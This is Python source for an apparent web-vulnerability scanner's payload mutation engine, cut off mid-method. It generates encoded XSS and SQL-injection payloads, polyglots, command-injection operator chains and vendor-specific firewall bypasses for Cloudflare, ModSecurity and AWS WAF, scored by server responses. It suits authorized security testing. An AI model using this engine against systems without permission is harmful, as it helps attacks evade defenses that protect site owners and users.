"""
Limitless Mutator - Unlimited depth mutation engine

Provides truly unlimited mutation depth with combinatorial explosion,
infinite variations, and no artificial limits. Includes advanced encoding,
WAF bypass, polyglot generation, intelligent evolution, and context-aware mutations.
"""

import random
import string
import base64
import html
import re
import os
import asyncio
from typing import List, Set, Optional, Dict, Any, Tuple, Iterator, AsyncIterator
from itertools import product, combinations, chain
from urllib.parse import quote, quote_plus, unquote
from collections import defaultdict, OrderedDict

from siorf.utils.logger import Logger


class LimitlessMutator:
    """
    Limitless mutator with unlimited depth and combinatorial explosion.
    
    Features:
    - Unlimited mutation depth
    - Combinatorial explosion
    - Infinite variations
    - No artificial limits
    - Context-aware infinite mutations
    - Intelligent evolution strategy
    - Polyglot payload generation
    - Advanced encoding (20+ types)
    - WAF bypass (15+ techniques)
    """
    
    def __init__(self, config: Optional[Dict[str, Any]] = None):
        """
        Initialize limitless mutator.
        
        Args:
            config: Optional configuration dictionary
        """
        self.config = config or {}
        self.logger = Logger.get_logger(__name__)
        
        # Mutation strategies
        self.strategy = self.config.get("strategy", "intelligent-evolution")
        self.diversity = self.config.get("diversity", "high")
        self.noise_injection = self.config.get("noise_injection", True)
        self.adaptive_depth = self.config.get("adaptive_depth", True)
        self.ml_prioritization = self.config.get("ml_prioritization", True)
        self.streaming_mutations = self.config.get("streaming_mutations", True)
        self.mutation_caching = self.config.get("mutation_caching", True)
        self.effectiveness_tracking = self.config.get("effectiveness_tracking", True)
        self.memory_optimization = self.config.get("memory_optimization", "lru")
        
        # Intelligent evolution tracking
        self.mutation_scores: Dict[str, float] = defaultdict(float)
        self.success_tracking: Dict[str, int] = defaultdict(int)
        self.response_history: List[Dict[str, Any]] = []
        self.effectiveness_scores: Dict[str, float] = defaultdict(float)  # Track mutation effectiveness
        self.finding_mutations: Set[str] = set()  # Mutations that led to findings
        
        # Track generated mutations to avoid duplicates
        self.generated_mutations: Set[str] = set()
        self.mutation_tree: Dict[str, List[str]] = {}  # Track mutation paths
        
        # LRU cache for mutations (if enabled)
        if self.mutation_caching and self.memory_optimization == "lru":
            self.mutation_cache: OrderedDict[str, str] = OrderedDict()
            # Hard limit on cache size to prevent memory exhaustion
            self.cache_size = min(
                self.config.get("cache_size", 10000),
                int(os.getenv("MUTATION_CACHE_MAX_SIZE", "10000"))
            )
        
        # Comprehensive encoding techniques (25+ types)
        self.encoding_techniques = [
            "url", "double_url", "triple_url", "html_entity", "html5_entity",
            "unicode", "unicode_hex", "unicode_decimal", "utf7", "utf16", "utf32",
            "base64", "base64_url", "base32", "hex", "hex_upper", "octal",
            "css_escape", "js_escape", "json_escape", "mixed_case", "obfuscated",
            "partial_encoding", "nested_encoding", "rot13", "ascii_art", "zero_width"
        ]
        
        # Comprehensive WAF bypass techniques (15+ types)
        self.waf_bypass_techniques = [
            "comment_injection", "tag_splitting", "attribute_splitting",
            "event_handler_obfuscation", "case_variation", "encoding_mix",
            "whitespace_variation", "null_byte", "unicode_normalization",
            "sql_comment", "function_obfuscation", "protocol_confusion",
            "case_insensitive", "cloudflare_bypass", "modsecurity_bypass",
            "aws_waf_bypass", "whitespace_normalization"
        ]

        # waf_fingerprinter.py detects these vendors (siorf/detection/
        # waf_fingerprinter.py VENDOR_SIGNATURES); only these three have a
        # dedicated bypass technique above. When the fingerprinted vendor is
        # known, that technique is tried first instead of last-of-17 - other
        # vendors (akamai/sucuri/imperva/f5_asm/generic) have no dedicated
        # technique yet, so they fall through to the unchanged default order.
        self._vendor_technique_priority: Dict[str, List[str]] = {
            "cloudflare": ["cloudflare_bypass"],
            "modsecurity": ["modsecurity_bypass"],
            "aws_waf": ["aws_waf_bypass"],
        }
        
        # Context-specific mutation strategies
        self.context_strategies = {
            "html-text": ["tag_injection", "entity_encoding", "comment_injection"],
            "html-attribute": ["attribute_injection", "quote_breaking", "event_handler"],
            "js-string": ["string_breaking", "unicode_escape", "template_literal"],
            "js-code": ["function_obfuscation", "eval_alternatives", "constructor_call"],
            "sql-query": ["comment_injection", "function_obfuscation", "encoding_mix"],
            "sql-string": ["quote_breaking", "hex_encoding", "char_function"],
            "json": ["json_escape", "unicode_escape", "nested_structures"],
            "xml": ["entity_injection", "cdata_section", "namespace_confusion"],
            "url": ["url_encoding", "double_encoding", "parameter_pollution"]
        }
        
        # Polyglot templates
        self.polyglot_templates = [
            "javascript:alert(1)/*",
            "';alert(1)//",
            "\"><script>alert(1)</script>",
            "';SELECT * FROM users--",
            "javascript:/*'/*\"/*`/*</script>",
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            "';alert(1);var x='",
            "javascript:alert(String.fromCharCode(88,83,83))",
            "<script>/*'/*\"/*`/*</script>"
        ]
    
    def _ordered_waf_techniques(self, waf_vendor: Optional[str]) -> List[str]:
        """Return waf_bypass_techniques with the fingerprinted vendor's
        dedicated technique (if any) moved to the front, so it's tried
        before the other 16 rather than in the same fixed order regardless
        of which WAF is actually in front of the target. Falls back to the
        unchanged default order for unmapped/unknown vendors."""
        priority = self._vendor_technique_priority.get((waf_vendor or "").lower())
        if not priority:
            return self.waf_bypass_techniques
        ordered = [t for t in priority if t in self.waf_bypass_techniques]
        ordered.extend(t for t in self.waf_bypass_techniques if t not in ordered)
        return ordered

    def mutate_unlimited(
        self,
        payload: str,
        context: str = "auto",
        max_iterations: Optional[int] = None,
        response_data: Optional[Dict[str, Any]] = None,
        waf_vendor: Optional[str] = None
    ) -> List[str]:
        """
        Generate unlimited mutations with no depth limits.

        Args:
            payload: Base payload
            context: Injection context
            max_iterations: Optional max iterations (None = unlimited)
            response_data: Optional response data for intelligent evolution
            waf_vendor: Optional fingerprinted WAF vendor (e.g. "cloudflare")
                - when known, that vendor's dedicated bypass technique is
                tried first instead of last-of-17

        Returns:
            List of mutated payloads (potentially very large)
        """
        # Reset if new payload
        if not self.generated_mutations:
            self.generated_mutations.clear()
            self.mutation_tree.clear()
        
        mutations = [payload]
        self.generated_mutations.add(payload)
        self.mutation_tree[payload] = []
        
        # Update mutation scores based on response
        if response_data:
            self._update_mutation_scores(payload, response_data)
        
        # Detect context if auto
        if context == "auto":
            context = self._detect_context(payload)
        
        # Combinatorial explosion
        if max_iterations is None or max_iterations == "unlimited" or max_iterations == "dynamic":
            # "Unlimited" means unbounded *variety*, not an unbounded runtime -
            # each iteration below can emit 50+ new mutations per input
            # mutation (26 encodings + 17 WAF-bypass techniques + context
            # strategies + combinatorial combine + nested encoding), and the
            # input set (focus_mutations) itself grows every iteration, so
            # without hard caps this is an uncontrolled exponential blowup
            # that never returns in practice (previously hung indefinitely
            # on `max_safe_iterations = 10000` alone, since 10000 iterations
            # of an exponentially-growing per-iteration cost is not a real
            # bound). Two independent caps make this actually terminate:
            # a total-output cap (max_total_mutations) and a per-iteration
            # input-set cap (max_focus_size) that bounds each iteration's
            # cost regardless of how large `mutations` has grown.
            iterations = 0
            max_safe_iterations = 10000  # Safety to prevent infinite loops
            max_total_mutations = int(self.config.get("max_total_mutations", 2000))
            max_focus_size = int(self.config.get("max_focus_size", 40))
            last_count = 1

            while iterations < max_safe_iterations and len(mutations) < max_total_mutations:
                # Intelligent evolution: prioritize high-scoring mutations
                if self.strategy == "intelligent-evolution" and self.mutation_scores:
                    # Sort mutations by score
                    sorted_mutations = sorted(
                        mutations,
                        key=lambda m: self.mutation_scores.get(m, 0.0),
                        reverse=True
                    )
                    # Focus on top 50% for next level
                    focus_mutations = sorted_mutations[:max(1, len(sorted_mutations) // 2)]
                else:
                    focus_mutations = mutations

                # Bound the per-iteration input set regardless of strategy -
                # the top-50% slice above can still be arbitrarily large once
                # `mutations` has grown across iterations.
                if len(focus_mutations) > max_focus_size:
                    focus_mutations = random.sample(focus_mutations, max_focus_size)

                new_mutations = self._generate_next_level(focus_mutations, context, iterations, waf_vendor)

                # Genetic crossover: once at least two scored survivors exist,
                # splice pairs of them together as an additional offspring
                # source alongside pure single-parent mutation above. Capped
                # at 20 offspring per generation regardless of population
                # size, matching the bounded-runtime discipline the rest of
                # this method already applies.
                if self.strategy == "intelligent-evolution" and len(focus_mutations) >= 2:
                    new_mutations = new_mutations + self.evolve_generation(focus_mutations, max_offspring=20)

                # Filter out duplicates
                unique_new = [m for m in new_mutations if m not in self.generated_mutations]

                if not unique_new:
                    # No new mutations found, try different strategy
                    if iterations > 10:
                        break
                    # Try polyglot generation
                    polyglots = self._generate_polyglots(payload, context)
                    unique_new = [p for p in polyglots if p not in self.generated_mutations]
                    if not unique_new:
                        break

                remaining_budget = max_total_mutations - len(mutations)
                if len(unique_new) > remaining_budget:
                    unique_new = unique_new[:max(0, remaining_budget)]

                mutations.extend(unique_new)
                self.generated_mutations.update(unique_new)

                # Track mutation paths
                for new_mut in unique_new:
                    parent = random.choice(focus_mutations) if focus_mutations else payload
                    if parent not in self.mutation_tree:
                        self.mutation_tree[parent] = []
                    self.mutation_tree[parent].append(new_mut)

                iterations += 1

                # Adaptive stopping: stop if growth rate is too low
                if self.adaptive_depth and len(unique_new) < last_count * 0.1:
                    if iterations > 50:  # Give it some iterations
                        break
                last_count = len(unique_new)
        else:
            # Limited iterations
            for i in range(max_iterations):
                new_mutations = self._generate_next_level(mutations, context, i, waf_vendor)
                unique_new = [m for m in new_mutations if m not in self.generated_mutations]
                mutations.extend(unique_new)
                self.generated_mutations.update(unique_new)

        return list(mutations)

    def _generate_next_level(
        self,
        current_mutations: List[str],
        context: str,
        iteration: int,
        waf_vendor: Optional[str] = None
    ) -> List[str]:
        """
        Generate next level of mutations from current set.

        Args:
            current_mutations: Current mutation set
            context: Injection context
            iteration: Current iteration number
            waf_vendor: Optional fingerprinted WAF vendor - see
                _ordered_waf_techniques()

        Returns:
            New mutations
        """
        new_mutations = []

        for mutation in current_mutations:
            # Apply all encoding techniques
            for encoding in self.encoding_techniques:
                encoded = self._apply_encoding(mutation, encoding, context)
                if encoded and encoded not in self.generated_mutations:
                    new_mutations.append(encoded)

            # Apply WAF bypass techniques (vendor-priority ordered)
            for bypass in self._ordered_waf_techniques(waf_vendor):
                bypassed = self._apply_waf_bypass(mutation, bypass, context)
                if bypassed and bypassed not in self.generated_mutations:
                    new_mutations.append(bypassed)
            
            # Apply context-specific mutations
            if context in self.context_strategies:
                for strategy in self.context_strategies[context]:
                    context_mut = self._apply_context_mutation(mutation, strategy, context)
                    if context_mut and context_mut not in self.generated_mutations:
                        new_mutations.append(context_mut)
            
            # Apply noise injection
            if self.noise_injection:
                noisy = self._inject_noise(mutation, context)
                if noisy and noisy not in self.generated_mutations:
                    new_mutations.append(noisy)
            
            # Combinatorial combinations
            if self.diversity == "high":
                combined = self._combinatorial_combine(mutation, context)
                new_mutations.extend([c for c in combined if c not in self.generated_mutations])
            
            # Nested encoding (multiple layers)
            if iteration < 5:  # Limit depth to prevent explosion
                nested = self._apply_nested_encoding(mutation, context, depth=2)
                new_mutations.extend([n for n in nested if n not in self.generated_mutations])
        
        return new_mutations
    
    def _apply_encoding(self, payload: str, encoding_type: str, context: str) -> Optional[str]:
        """Apply specific encoding type with context awareness."""
        try:
            if encoding_type == "url":
                return quote(payload)
            elif encoding_type == "double_url":
                return quote(quote(payload))
            elif encoding_type == "triple_url":
                return quote(quote(quote(payload)))
            elif encoding_type == "html_entity":
                return html.escape(payload)
            elif encoding_type == "html5_entity":
                # HTML5 named entities
                result = payload
                result = result.replace("<", "&lt;").replace(">", "&gt;")
                result = result.replace("&", "&amp;").replace('"', "&quot;")
                result = result.replace("'", "&#x27;")
                return result
            elif encoding_type == "unicode":
                return "".join([f"\\u{ord(c):04x}" for c in payload])
            elif encoding_type == "unicode_hex":
                return "".join([f"\\u{hex(ord(c))[2:].zfill(4)}" for c in payload])
            elif encoding_type == "unicode_decimal":
                return "".join([f"&#{ord(c)};" for c in payload])
            elif encoding_type == "utf7":
                # UTF-7 encoding
                return payload.encode('utf-7').decode('ascii', errors='ignore')
            elif encoding_type == "utf16":
                return payload.encode('utf-16-le').hex()
            elif encoding_type == "utf32":
                return payload.encode('utf-32-le').hex()
            elif encoding_type == "base64":
                return base64.b64encode(payload.encode()).decode()
            elif encoding_type == "base64_url":
                return base64.urlsafe_b64encode(payload.encode()).decode()
            elif encoding_type == "base32":
                return base64.b32encode(payload.encode()).decode()
            elif encoding_type == "hex":
                return "".join([f"\\x{ord(c):02x}" for c in payload])
            elif encoding_type == "hex_upper":
                return "".join([f"\\x{ord(c):02X}" for c in payload])
            elif encoding_type == "octal":
                return "".join([f"\\{oct(ord(c))[2:].zfill(3)}" for c in payload])
            elif encoding_type == "css_escape":
                return "".join([f"\\{hex(ord(c))[2:]} " for c in payload])
            elif encoding_type == "js_escape":
                return payload.encode('unicode_escape').decode('ascii')
            elif encoding_type == "json_escape":
                import json
                return json.dumps(payload)[1:-1]  # Remove quotes
            elif encoding_type == "mixed_case":
                return self._random_case(payload)
            elif encoding_type == "obfuscated":
                return self._obfuscate(payload)
            elif encoding_type == "partial_encoding":
                return self._partial_encode(payload, context)
            elif encoding_type == "nested_encoding":
                # Apply multiple encodings
                result = quote(payload)
                result = base64.b64encode(result.encode()).decode()
                return result
            elif encoding_type == "rot13":
                # ROT13 encoding
                def rot13_char(c):
                    if 'a' <= c <= 'z':
                        return chr((ord(c) - ord('a') + 13) % 26 + ord('a'))
                    elif 'A' <= c <= 'Z':
                        return chr((ord(c) - ord('A') + 13) % 26 + ord('A'))
                    return c
                return "".join(rot13_char(c) for c in payload)
            elif encoding_type == "ascii_art":
                # ASCII art obfuscation (simplified)
                return "".join([f"&#{ord(c)};" for c in payload[:50]])  # Limit length
            elif encoding_type == "zero_width":
                # Zero-width character injection
                zero_width_chars = ["\u200b", "\u200c", "\u200d", "\ufeff"]
                result = ""
                for i, c in enumerate(payload):
                    result += c
                    if i % 3 == 0 and random.random() < 0.3:
                        result += random.choice(zero_width_chars)
                return result
        except Exception as e:
            self.logger.debug(f"Encoding {encoding_type} failed: {e}")
            return None
        return None
    
    def _apply_waf_bypass(self, payload: str, technique: str, context: str) -> Optional[str]:
        """Apply WAF bypass technique."""
        try:
            if technique == "comment_injection":
                # HTML comment injection
                if "<script" in payload.lower():
                    return payload.replace("<script", "<scr<!-- -->ipt")
                elif "<img" in payload.lower():
                    return payload.replace("<img", "<im<!-- -->g")
                return payload.replace("script", "scr<!-- -->ipt")
            
            elif technique == "tag_splitting":
                # Split tags across lines/whitespace
                if "<script" in payload.lower():
                    return payload.replace("<script", "<scr\nipt")
                return payload.replace("<", "<\n")
            
            elif technique == "attribute_splitting":
                # Split attributes
                return payload.replace("onerror=", "on\nerror=")
            
            elif technique == "event_handler_obfuscation":
                # Obfuscate event handlers
                handlers = ["onerror", "onload", "onclick", "onmouseover"]
                for handler in handlers:
                    if handler in payload.lower():
                        # Use String.fromCharCode or eval
                        return payload.replace(handler, f"on{random.choice(['error', 'load'])}")
                return payload
            
            elif technique == "case_variation":
                return self._random_case(payload)
            
            elif technique == "encoding_mix":
                # Mix different encodings
                parts = list(payload)
                result = ""
                for i, char in enumerate(parts):
                    if i % 3 == 0:
                        result += quote(char)
                    elif i % 3 == 1:
                        result += f"&#{ord(char)};"
                    else:
                        result += char
                return result
            
            elif technique == "whitespace_variation":
                return payload.replace(" ", random.choice(["", "\t", "\n", "\r", "\r\n", "\f", "\v"]))
            
            elif technique == "null_byte":
                return payload.replace(" ", "\x00")
            
            elif technique == "unicode_normalization":
                # Use unicode variants
                return payload.replace("a", "\u0430")  # Cyrillic 'a' looks like Latin 'a'
            
            elif technique == "sql_comment":
                # SQL comment injection
                return payload.replace(" ", "/**/")
            
            elif technique == "function_obfuscation":
                # Obfuscate function names
                if "alert" in payload.lower():
                    return payload.replace("alert", "String.fromCharCode")
                return payload
            
            elif technique == "protocol_confusion":
                # Protocol confusion
                if payload.startswith("javascript:"):
                    return payload.replace("javascript:", "java\nscript:")
                return payload
            
            elif technique == "case_insensitive":
                # Case-insensitive bypass
                return payload.swapcase()
            
            elif technique == "cloudflare_bypass":
                # Cloudflare-specific bypasses
                if "<script" in payload.lower():
                    return payload.replace("<script", "<scr<script>ipt")
                return payload
            
            elif technique == "modsecurity_bypass":
                # ModSecurity bypasses
                return payload.replace("union", "uni/**/on")
            
            elif technique == "aws_waf_bypass":
                # AWS WAF bypasses
                return payload.replace("select", "sel/**/ect")
            
            elif technique == "whitespace_normalization":
                # Multiple whitespace variations
                return payload.replace(" ", "\t\t")
        except Exception as e:
            self.logger.debug(f"WAF bypass {technique} failed: {e}")
            return None
        return None
    
    def _apply_context_mutation(self, payload: str, strategy: str, context: str) -> Optional[str]:
        """Apply context-specific mutation strategy."""
        try:
            if strategy == "tag_injection" and context == "html-text":
                return f"<script>{payload}</script>"
            
            elif strategy == "entity_encoding" and context in ["html-text", "html-attribute"]:
                return html.escape(payload)
            
            elif strategy == "attribute_injection" and context == "html-attribute":
                return f'"{payload}"'
            
            elif strategy == "quote_breaking" and context in ["html-attribute", "sql-string"]:
                return payload.replace("'", "\\'").replace('"', '\\"')
            
            elif strategy == "event_handler" and context == "html-attribute":
                return f'onerror="{payload}"'
            
            elif strategy == "string_breaking" and context == "js-string":
                return f'"{payload}"'
            
            elif strategy == "template_literal" and context == "js-string":
                return f"`{payload}`"
            
            elif strategy == "eval_alternatives" and context == "js-code":
                alternatives = ["Function", "setTimeout", "setInterval"]
                alt = random.choice(alternatives)
                return f"{alt}('{payload}')"
            
            elif strategy == "constructor_call" and context == "js-code":
                return f"new Function('{payload}')"
            
            elif strategy == "comment_injection" and context == "sql-query":
                return f"{payload}--"
            
            elif strategy == "char_function" and context == "sql-string":
                # Use CHAR() function
                chars = ",".join([str(ord(c)) for c in payload[:10]])
                return f"CHAR({chars})"
            
            elif strategy == "nested_structures" and context == "json":
                return f'{{"data": "{payload}"}}'
        except Exception:
            return None
        return None
    
    def _generate_polyglots(self, payload: str, context: str) -> List[str]:
        """Generate polyglot payloads."""
        polyglots = []
        
        # Multi-format polyglots
        polyglots.append(f"javascript:{payload}/*")
        polyglots.append(f"';{payload}//")
        polyglots.append(f'">{payload}</script>')
        polyglots.append(f"';SELECT * FROM users WHERE id={payload}--")
        polyglots.append(f"javascript:/*'/*\"/*`/*{payload}*/")
        polyglots.append(f"<img src=x onerror={payload}>")
        polyglots.append(f"<svg/onload={payload}>")
        polyglots.append(f"';{payload};var x='")
        
        # Chameleon polyglots (adapt to context)
        if context == "html-text":
            polyglots.append(f"<script>{payload}</script>")
        elif context == "html-attribute":
            polyglots.append(f'onerror="{payload}"')
        elif context == "js-string":
            polyglots.append(f'"{payload}"')
        elif context == "sql-query":
            polyglots.append(f"{payload}--")
        
        # Combine with templates
        for template in self.polyglot_templates:
            if payload in template or len(payload) < 20:
                combined = template.replace("alert(1)", payload)
                polyglots.append(combined)
        
        return polyglots
    
    def _combinatorial_combine(self, payload: str, context: str) -> List[str]:
        """Generate combinatorial combinations."""
        combinations_list = []
        
        # Expand delimiter combinations
        delimiters = ["", " ", ";", "|", "&", "&&", "||", "\n", "\r\n", "\t"]
        operators = ["&&", "||", ";", "|", "&", "`", "$(", "$((", "`"]
        
        # Delimiter combinations
        for delim in delimiters[:10]:  # Limit to prevent explosion
            if delim:
                combinations_list.append(f"{payload}{delim}{payload}")
                combinations_list.append(f"{payload}{delim}test{delim}{payload}")
        
        # Operator combinations
        for op in operators[:5]:
            combinations_list.append(f"{payload}{op}test")
            combinations_list.append(f"test{op}{payload}")
        
        # Function chaining
        if context in ["js-code", "js-string"]:
            combinations_list.append(f"eval({payload})")
            combinations_list.append(f"Function({payload})")
            combinations_list.append(f"setTimeout({payload}, 0)")
        
        # Parameter pollution
        combinations_list.append(f"{payload}&{payload}=test")
        combinations_list.append(f"{payload};{payload}=test")
        
        return combinations_list
    
    def _apply_nested_encoding(self, payload: str, context: str, depth: int = 2) -> List[str]:
        """Apply nested encoding (multiple layers)."""
        nested = []
        
        if depth <= 0:
            return nested
        
        # Layer 1: URL encode
        url_encoded = quote(payload)
        nested.append(url_encoded)
        
        # Layer 2: Base64 encode the URL-encoded
        if depth >= 2:
            b64_encoded = base64.b64encode(url_encoded.encode()).decode()
            nested.append(b64_encoded)
            
            # Layer 3: URL encode the Base64
            if depth >= 3:
                nested.append(quote(b64_encoded))
        
        # HTML entity + URL
        html_encoded = html.escape(payload)
        nested.append(quote(html_encoded))
        
        return nested
    
    def _partial_encode(self, payload: str, context: str) -> str:
        """Partially encode payload (only specific characters)."""
        result = ""
        encode_chars = ["<", ">", "'", '"', "&", " ", ";"]
        
        for char in payload:
            if char in encode_chars:
                if context in ["html-text", "html-attribute"]:
                    result += html.escape(char)
                elif context in ["url"]:
                    result += quote(char)
                else:
                    result += f"&#{ord(char)};"
            else:
                result += char
        
        return result
    
    def _inject_noise(self, payload: str, context: str) -> str:
        """Inject noise into payload."""
        noise_chars = ["\x00", "\x01", "\x02", "\t", "\n", "\r", "\r\n", "\f", "\v"]
        if random.random() < 0.3:  # 30% chance
            pos = random.randint(0, len(payload))
            noise = random.choice(noise_chars)
            return payload[:pos] + noise + payload[pos:]
        return payload
    
    def _random_case(self, text: str) -> str:
        """Random case variation."""
        return "".join([c.upper() if random.random() < 0.5 else c.lower() for c in text])
    
    def _obfuscate(self, text: str) -> str:
        """Obfuscate payload with random characters."""
        obfuscated = ""
        for c in text:
            obfuscated += c
            if random.random() < 0.1:  # 10% chance
                obfuscated += random.choice(string.ascii_letters + string.digits)
        return obfuscated
    
    def _detect_context(self, payload: str) -> str:
        """Detect injection context from payload."""
        payload_lower = payload.lower()
        
        if "<script" in payload_lower or "</script>" in payload_lower:
            return "html-text"
        elif "onerror=" in payload_lower or "onload=" in payload_lower:
            return "html-attribute"
        elif "alert(" in payload_lower or "eval(" in payload_lower:
            return "js-code"
        elif payload_lower.startswith("javascript:"):
            return "js-code"
        elif "select" in payload_lower or "union" in payload_lower:
            return "sql-query"
        elif "'" in payload or '"' in payload:
            if "{" in payload or "}" in payload:
                return "json"
            return "js-string"
        elif "<" in payload and ">" in payload:
            return "xml"
        
        return "auto"
    
    def _update_mutation_scores(self, payload: str, response_data: Dict[str, Any]):
        """Update mutation scores based on response data (intelligent evolution)."""
        # Extract indicators from response
        status_code = response_data.get("status_code", 200)
        body = response_data.get("body", "")
        headers = response_data.get("headers", {})
        
        # Calculate score based on indicators
        score = 0.0
        
        # Higher score for error responses (potential vulnerability)
        if 500 <= status_code < 600:
            score += 0.5
        elif 400 <= status_code < 500:
            score += 0.3
        
        # Higher score if payload is reflected
        if payload in str(body):
            score += 0.4
        
        # Higher score for SQL errors
        sql_errors = ["mysql", "sql syntax", "postgresql", "oracle", "mssql"]
        if any(error in str(body).lower() for error in sql_errors):
            score += 0.6
        
        # Higher score for XSS indicators
        xss_indicators = ["<script", "onerror", "alert("]
        if any(indicator in str(body).lower() for indicator in xss_indicators):
            score += 0.5
        
        # Update scores
        self.mutation_scores[payload] = score
        self.success_tracking[payload] = self.success_tracking.get(payload, 0) + 1
    
    def update_mutation_score(self, payload: str, response_data: Dict[str, Any]) -> None:
        """
        Public method to update mutation scores based on response data.
        
        Args:
            payload: The payload that was tested
            response_data: Response data dictionary with status_code, body, headers
        """
        self._update_mutation_scores(payload, response_data)
    
    def get_top_mutations(self, limit: int = 10) -> List[Tuple[str, float]]:
        """Get top-scoring mutations for intelligent evolution."""
        sorted_mutations = sorted(
            self.mutation_scores.items(),
            key=lambda x: x[1],
            reverse=True
        )
        return sorted_mutations[:limit]

    def crossover_payloads(self, parent_a: str, parent_b: str) -> List[str]:
        """
        Splice two payloads together (genetic crossover), producing
        offspring that combine fragments of both parents rather than only
        mutating a single lineage. This is the piece intelligent-evolution's
        existing top-50%-survival selection loop was missing: it already
        does fitness-based selection and generational mutation, but every
        offspring descended from exactly one parent. Crossover lets a
        high-scoring SQLi fragment from one candidate combine with a
        high-scoring WAF-bypass encoding from another.

        Returns up to 2 offspring (single-point and reversed-order splice);
        callers are expected to score/filter these the same as any other
        mutation via update_mutation_score.
        """
        if not parent_a or not parent_b:
            return []
        offspring: List[str] = []

        split_a = random.randint(1, max(1, len(parent_a) - 1)) if len(parent_a) > 1 else len(parent_a)
        split_b = random.randint(1, max(1, len(parent_b) - 1)) if len(parent_b) > 1 else len(parent_b)

        child_1 = parent_a[:split_a] + parent_b[split_b:]
        if child_1 and child_1 not in self.generated_mutations:
            offspring.append(child_1)

        child_2 = parent_b[:split_b] + parent_a[split_a:]
        if child_2 and child_2 != child_1 and child_2 not in self.generated_mutations:
            offspring.append(child_2)

        return offspring

    def evolve_generation(self, population: List[str], max_offspring: int = 20) -> List[str]:
        """
        One generational step of true genetic evolution: select the
        top-scoring half of `population` (by mutation_scores, defaulting
        unscored payloads to 0.0 so untested candidates don't crowd out
        proven ones), then produce offspring via crossover between random
        pairs from that surviving pool. Bounded by max_offspring so a caller
        can compose this with mutate_unlimited's existing mutation-only
        expansion without unbounded population growth across generations.

        Does not mutate self.generated_mutations - like _generate_next_level,
        this is a pure generator; the caller is responsible for de-duplicating
        against generated_mutations and updating it, the same way
        mutate_unlimited already does for _generate_next_level's output.
        """
        if len(population) < 2:
            return list(population)

        survivors = sorted(
            population,
            key=lambda p: self.mutation_scores.get(p, 0.0),
            reverse=True,
        )[:max(2, len(population) // 2)]

        offspring: List[str] = []
        seen_this_call: Set[str] = set()
        attempts = 0
        max_attempts = max_offspring * 3  # crossover can produce duplicates/empties; bound retries, not just successes
        while len(offspring) < max_offspring and attempts < max_attempts:
            attempts += 1
            parent_a, parent_b = random.sample(survivors, 2) if len(survivors) >= 2 else (survivors[0], survivors[0])
            for child in self.crossover_payloads(parent_a, parent_b):
                if len(offspring) >= max_offspring:
                    break
                if child in seen_this_call:
                    continue
                seen_this_call.add(child)
                offspring.append(child)

        return offspring
    
    def mutate_unlimited_stream(
        self,
        payload: str,
        context: str = "auto",
        max_iterations: Optional[int] = None,
        response_data: Optional[Dict[str, Any]] = None,
        waf_vendor: Optional[str] = None
    ) -> Iterator[str]:
        """
        Generate unlimited mutations as a stream (generator).

        Args:
            payload: Base payload
            context: Injection context
            max_iterations: Optional max iterations (None = unlimited)
            response_data: Optional response data for intelligent evolution
            waf_vendor: Optional fingerprinted WAF vendor - see
                _ordered_waf_techniques()

        Yields:
            Mutated payloads one at a time
        """
        # Reset if new payload
        if not self.generated_mutations:
            self.generated_mutations.clear()
            self.mutation_tree.clear()
        
        # Update mutation scores based on response
        if response_data:
            self._update_mutation_scores(payload, response_data)
        
        # Detect context if auto
        if context == "auto":
            context = self._advanced_context_detection(payload)
        
        # Yield base payload first
        if payload not in self.generated_mutations:
            self.generated_mutations.add(payload)
            yield payload
        
        # Combinatorial explosion with streaming - same unbounded-growth risk
        # as mutate_unlimited above (current_mutations can grow every
        # iteration with no cap on its size or on total mutations yielded),
        # so it needs the same two caps: total-output and per-iteration
        # input-set size. See the comment in mutate_unlimited for why
        # max_safe_iterations alone doesn't bound runtime.
        if max_iterations is None or max_iterations == "unlimited" or max_iterations == "dynamic":
            iterations = 0
            max_safe_iterations = 10000
            max_total_mutations = int(self.config.get("max_total_mutations", 2000))
            max_focus_size = int(self.config.get("max_focus_size", 40))
            total_yielded = 1  # base payload already yielded above
            last_count = 1
            current_mutations = [payload]

            while iterations < max_safe_iterations and total_yielded < max_total_mutations:
                # ML-based prioritization if enabled
                if self.ml_prioritization and self.mutation_scores:
                    focus_mutations = self._ml_prioritize_mutations(current_mutations)
                elif self.strategy == "intelligent-evolution" and self.mutation_scores:
                    sorted_mutations = sorted(
                        current_mutations,
                        key=lambda m: self.mutation_scores.get(m, 0.0),
                        reverse=True
                    )
                    focus_mutations = sorted_mutations[:max(1, len(sorted_mutations) // 2)]
                else:
                    focus_mutations = current_mutations

                if len(focus_mutations) > max_focus_size:
                    focus_mutations = random.sample(focus_mutations, max_focus_size)

                new_mutations = []
                for mutation in focus_mutations:
                    for new_mut in self._generate_next_level_stream(mutation, context, iterations, waf_vendor):
                        if new_mut not in self.generated_mutations:
                            self.generated_mutations.add(new_mut)
                            new_mutations.append(new_mut)
                            total_yielded += 1
                            yield new_mut
                            if total_yielded >= max_total_mutations:
                                return

                if not new_mutations:
                    if iterations > 10:
                        break
                    # Try polyglot generation
                    polyglots = self._generate_polyglots(payload, context)
                    for poly in polyglots:
                        if poly not in self.generated_mutations:
                            self.generated_mutations.add(poly)
                            new_mutations.append(poly)
                            total_yielded += 1
                            yield poly
                            if total_yielded >= max_total_mutations:
                                return
                    if not new_mutations:
                        break

                current_mutations = new_mutations
                iterations += 1

                # Adaptive stopping
                if self.adaptive_depth and len(new_mutations) < last_count * 0.1:
                    if iterations > 50:
                        break
                last_count = len(new_mutations)
        else:
            # Limited iterations
            current_mutations = [payload]
            for i in range(max_iterations):
                new_mutations = []
                for mutation in current_mutations:
                    for new_mut in self._generate_next_level_stream(mutation, context, i, waf_vendor):
                        if new_mut not in self.generated_mutations:
                            self.generated_mutations.add(new_mut)
                            new_mutations.append(new_mut)
                            yield new_mut
                current_mutations = new_mutations
                if not new_mutations:
                    break

    async def mutate_unlimited_async(
        self,
        payload: str,
        context: str = "auto",
        max_iterations: Optional[int] = None,
        response_data: Optional[Dict[str, Any]] = None,
        waf_vendor: Optional[str] = None
    ) -> AsyncIterator[str]:
        """
        Generate unlimited mutations asynchronously.

        Args:
            payload: Base payload
            context: Injection context
            max_iterations: Optional max iterations (None = unlimited)
            response_data: Optional response data for intelligent evolution
            waf_vendor: Optional fingerprinted WAF vendor - see
                _ordered_waf_techniques()

        Yields:
            Mutated payloads one at a time (async)
        """
        # Use streaming but make it async
        for mutation in self.mutate_unlimited_stream(payload, context, max_iterations, response_data, waf_vendor):
            yield mutation
            await asyncio.sleep(0)  # Yield control

    def _generate_next_level_stream(
        self,
        mutation: str,
        context: str,
        iteration: int,
